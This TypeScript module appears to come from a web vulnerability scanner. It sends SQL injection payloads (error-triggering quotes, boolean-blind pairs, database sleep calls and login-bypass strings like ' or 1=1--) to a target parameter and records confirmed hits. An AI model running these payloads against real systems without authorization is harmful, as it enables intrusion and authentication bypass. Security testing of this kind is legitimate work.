import { request, type FetchResult } from "../core/http.js";
import { normalizeBody, charSimilarity, escapeRegex } from "../core/text.js";
import { judge, type MissReason, type Verdict } from "../core/verdict.js";
import { writeJson, writeArtifact } from "../core/artifacts.js";

/** SQL injection differential probe: syntax-error oracles (quote balancing),
 *  boolean blind (AND 1=1 vs AND 1=2), time-based (sleep, bounded),
 *  and authentication-bypass grammar. Verdicts require differential proof:
 *  error-signature, boolean divergence, or timing divergence vs controls.
 *  The error-signature regex and the ≥2800ms time oracle are module-local;
 *  whether a response is a login wall / soft-404 / WAF page / denial — and so
 *  cannot carry evidence — is decided by core/verdict. */

export interface SqliInput {
  readonly url: string;
  readonly method?: string;
  /** param location+name template: ?q=VALUE query default; body:{...,"q":"VALUE"} via bodyTemplate */
  readonly param: string;
  readonly in?: "query" | "body";
  readonly bodyTemplate?: string;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly bearer?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
  /** authentication-bypass mode: target is a login endpoint, success = auth response */
  readonly authBypass?: boolean;
}
export interface SqliCase {
  readonly payload: string;
  readonly technique: string;
  readonly status: number;
  readonly ms: number;
  readonly len: number;
  readonly signal: string | null;
}
export interface SqliResult {
  readonly probed: number;
  readonly confirmed: { technique: string; payload: string; evidence: string }[];
  readonly leads: { technique: string; payload: string; evidence: string }[];
  readonly cases: SqliCase[];
  readonly artifacts: { path: string; bytes: number }[];
}

const ERR_SIG = /sqlITE|syntax error|unterminated|sqlite3?\.(?:OperationalError|DatabaseError)|SQLException|SQLSTATE|pg_query|mysql_fetch|ORA-\d{5}|bad SQL|near \".+?\": syntax error|Unexpected path|error in your SQL syntax|Unclosed quotation mark|Doctrine\\\\DBAL|PDOException|Microsoft OLE DB Provider for SQL Server|PostgreS?QL.{0,40}ERROR|ERROR:.{0,40}(?:syntax|relation|column)/i;
/** Time-blind oracle: a payload that asks for a 3s delay is confirmed at this response time. */
const TIME_BLIND_MS = 2800;
/** Login-page re-render tolerance: an auth-bypass hit must differ from the baseline page by more than this. */
const AUTH_BYPASS_SIM_MAX = 0.95;

/** Reasons for which a response is a generic non-evidence page: whatever it says,
 *  a WAF block, a login wall, a soft-404, an SPA shell or a 200 denial cannot be
 *  an injection oracle. A plain 4xx/5xx is NOT in this set — an error page is a
 *  legitimate probe outcome (often the hit itself) and is gated by the signature rules below. */
const NON_EVIDENCE: ReadonlySet<MissReason> = new Set<MissReason>(["waf-blocked", "login-redirect", "login-page", "soft-404", "shell-page", "deniedish-200", "redirect"]);

const carriesEvidence = (v: Verdict): boolean => v.kind === "hit" || !NON_EVIDENCE.has(v.reason);

export const probeSqli = async (input: SqliInput): Promise<SqliResult> => {
  const method = input.method ?? (input.in === "body" ? "POST" : "GET");
  const where = input.in ?? "query";
  const build = (payload: string): { url: string; body?: string } => {
    if (where === "body") {
      const tpl = input.bodyTemplate ?? "{}";
      const filled = tpl.replace(new RegExp(`("${escapeRegex(input.param)}"\\s*:\\s*")([^"]*)(")`), `$1${payload.replace(/\$/g, "$$$$")}$3`);
      return { url: input.url, body: filled };
    }
    const u = new URL(input.url);
    u.searchParams.set(input.param, payload);
    return { url: u.toString() };
  };
  const hdrs = { ...(input.bearer ? { authorization: `Bearer ${input.bearer}` } : {}), ...(input.headers ?? {}) };
  /** One probe: the frozen case record plus the full response for the oracles. */
  const send = async (payload: string): Promise<{ case: SqliCase; resp: FetchResult }> => {
    const { url, body } = build(payload);
    const t0 = Date.now();
    const r = await request(url, { method, body, headers: body ? { "content-type": "application/json", ...hdrs } : hdrs, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000, identity: { kind: "cookie", value: input.cookie } as const });
    const ms = Date.now() - t0;
    return { case: { payload, technique: "", status: r.status, ms, len: r.bytes, signal: ERR_SIG.test(r.body) ? "error-signature" : null }, resp: r };
  };
  const base = await send(where === "body" ? (input.bodyTemplate ? String(new RegExp(`"${escapeRegex(input.param)}"\\s*:\\s*"([^"]*)"`).exec(input.bodyTemplate)?.[1] ?? "") : "") : (new URL(input.url).searchParams.get(input.param) ?? ""));
  const cases: SqliCase[] = [{ ...base.case, payload: "(baseline)", technique: "baseline" }];
  const confirmed: SqliResult["confirmed"] = [];
  const leads: SqliResult["leads"] = [];
  // Every oracle below compares against the clean baseline through judge: a login
  // wall, soft-404, WAF page or denial cannot carry evidence no matter what it says.
  const verdictOn = (r: FetchResult): Verdict => judge({ unchanged: base.resp }, r, { requestedPath: new URL(r.url).pathname });
  const evidence = (r: FetchResult): string => { const v = verdictOn(r); return v.evidence; };

  // 1) 语法oracle: 单引号/双引号/反引号 → 错误签名. The signature must be NEW relative to
  //    the baseline (a baseline that already leaks errors proves nothing) and sit on real content.
  for (const q of ["'", "\"", "`", "'\"", "\\'"]) {
    const { case: c, resp } = await send(q);
    cases.push(c);
    const v = verdictOn(resp);
    if (!ERR_SIG.test(resp.body) || ERR_SIG.test(base.resp.body)) continue;
    if (carriesEvidence(v)) confirmed.push({ technique: "error-oracle", payload: q, evidence: `SQL error signature absent from baseline (status ${c.status}, ${c.len}B vs baseline ${base.case.status}/${base.case.len}B)` });
    else leads.push({ technique: "error-oracle", payload: q, evidence: `SQL error text on a ${v.kind === "miss" ? v.reason : "non-evidence"} page — not an oracle (${v.evidence})` });
  }
  // 2) 布尔盲注: AND 1=1 vs AND 1=2 (数值上下文) / ' AND '1'='1 vs ' AND '1'='2 (字符串上下文)
  const pairBase = base.case.payload ? base.case.payload : "1";
  for (const [t, f] of [[`' AND '1'='1`, `' AND '1'='2`], [`${pairBase} AND 1=1`, `${pairBase} AND 1=2`], [`' OR '1'='1`, `' OR '1'='2`]] as [string, string][]) {
    const { case: truthy, resp: tResp } = await send(t);
    const { case: falsy, resp: fResp } = await send(f);
    cases.push({ ...truthy, payload: t, technique: "boolean-blind" }, { ...falsy, payload: f, technique: "boolean-blind" });
    // Both branches must be real content: a login wall or WAF page answering one branch is a miss, not a divergence.
    if (!carriesEvidence(verdictOn(tResp)) || !carriesEvidence(verdictOn(fResp))) continue;
    const diverge = truthy.status !== falsy.status || truthy.len !== falsy.len;
    if (truthy.status === base.case.status && truthy.status !== falsy.status && truthy.status >= 200 && truthy.status < 300) {
      confirmed.push({ technique: "boolean-blind", payload: `${t} / ${f}`, evidence: `truthy ${truthy.status}/${truthy.len}B vs falsy ${falsy.status}/${falsy.len}B — boolean context proven` });
    } else if (diverge && truthy.len !== falsy.len && Math.abs(truthy.len - falsy.len) > 2) {
      leads.push({ technique: "boolean-blind", payload: `${t} / ${f}`, evidence: `length divergence ${truthy.len}B vs ${falsy.len}B (statuses ${truthy.status}/${falsy.status})` });
    }
  }
  // 3) 时间盲注(有界): sqlite/pgsql/mysql 各一句, 3s阈值 — timing is compared here (judge has no clock),
  //    but only counted when the response is real content: a WAF/login/soft-404 page that arrives late is not an oracle.
  for (const p of ["' || (SELECT sqlite_sleep(3000)) || '", "'; SELECT pg_sleep(3)--", "' AND SLEEP(3)--", "1;WAITFOR DELAY '0:0:3'--"]) {
    const { case: c, resp } = await send(p);
    cases.push({ ...c, payload: p, technique: "time-blind" });
    if (c.ms < TIME_BLIND_MS || base.case.ms >= TIME_BLIND_MS) continue;
    const v = verdictOn(resp);
    if (carriesEvidence(v)) confirmed.push({ technique: "time-blind", payload: p, evidence: `${c.ms}ms response vs ${base.case.ms}ms baseline (${v.evidence})` });
    else leads.push({ technique: "time-blind", payload: p, evidence: `${c.ms}ms but ${v.kind === "miss" ? v.reason : "non-evidence"}: ${v.evidence}` });
  }
  // 4) 认证绕过模式: 目标为login时, 特征payload直接判 — a hit is an auth response the baseline did not give
  if (input.authBypass === true) {
    for (const p of ["' or 1=1--", "' or true--", "' or '1'='1", "admin'--", "' UNION SELECT 1--"]) {
      const { case: c, resp } = await send(p);
      cases.push({ ...c, payload: p, technique: "auth-bypass" });
      // judge decides whether the response is real content (not the login page re-rendered, not a WAF/soft-404 page).
      if (!carriesEvidence(verdictOn(resp))) continue;
      const sim = charSimilarity(normalizeBody(resp.body), normalizeBody(base.resp.body));
      if (c.status >= 200 && c.status < 300 && c.len > Math.max(base.case.len * 0.5, 50) && sim < AUTH_BYPASS_SIM_MAX) {
        confirmed.push({ technique: "auth-bypass", payload: p, evidence: `authentication material returned (status ${c.status}, ${c.len}B vs baseline ${base.case.len}B, sim ${sim.toFixed(2)}, ${evidence(resp)})` });
      }
    }
  }
  const artifacts = [
    await writeJson(input.outputRoot, "sqli_cases.json", cases),
    await writeArtifact(input.outputRoot, "sqli_findings.md", ["# SQL injection", "", `confirmed: ${confirmed.length}, leads: ${leads.length}`, "", ...confirmed.map(f => `- **CONFIRMED [${f.technique}]** \`${f.payload.slice(0, 80)}\` — ${f.evidence}`), ...leads.map(f => `- lead [${f.technique}] \`${f.payload.slice(0, 80)}\` — ${f.evidence}`)].join("\n")),
  ];
  return { probed: cases.length, confirmed, leads, cases, artifacts };
};
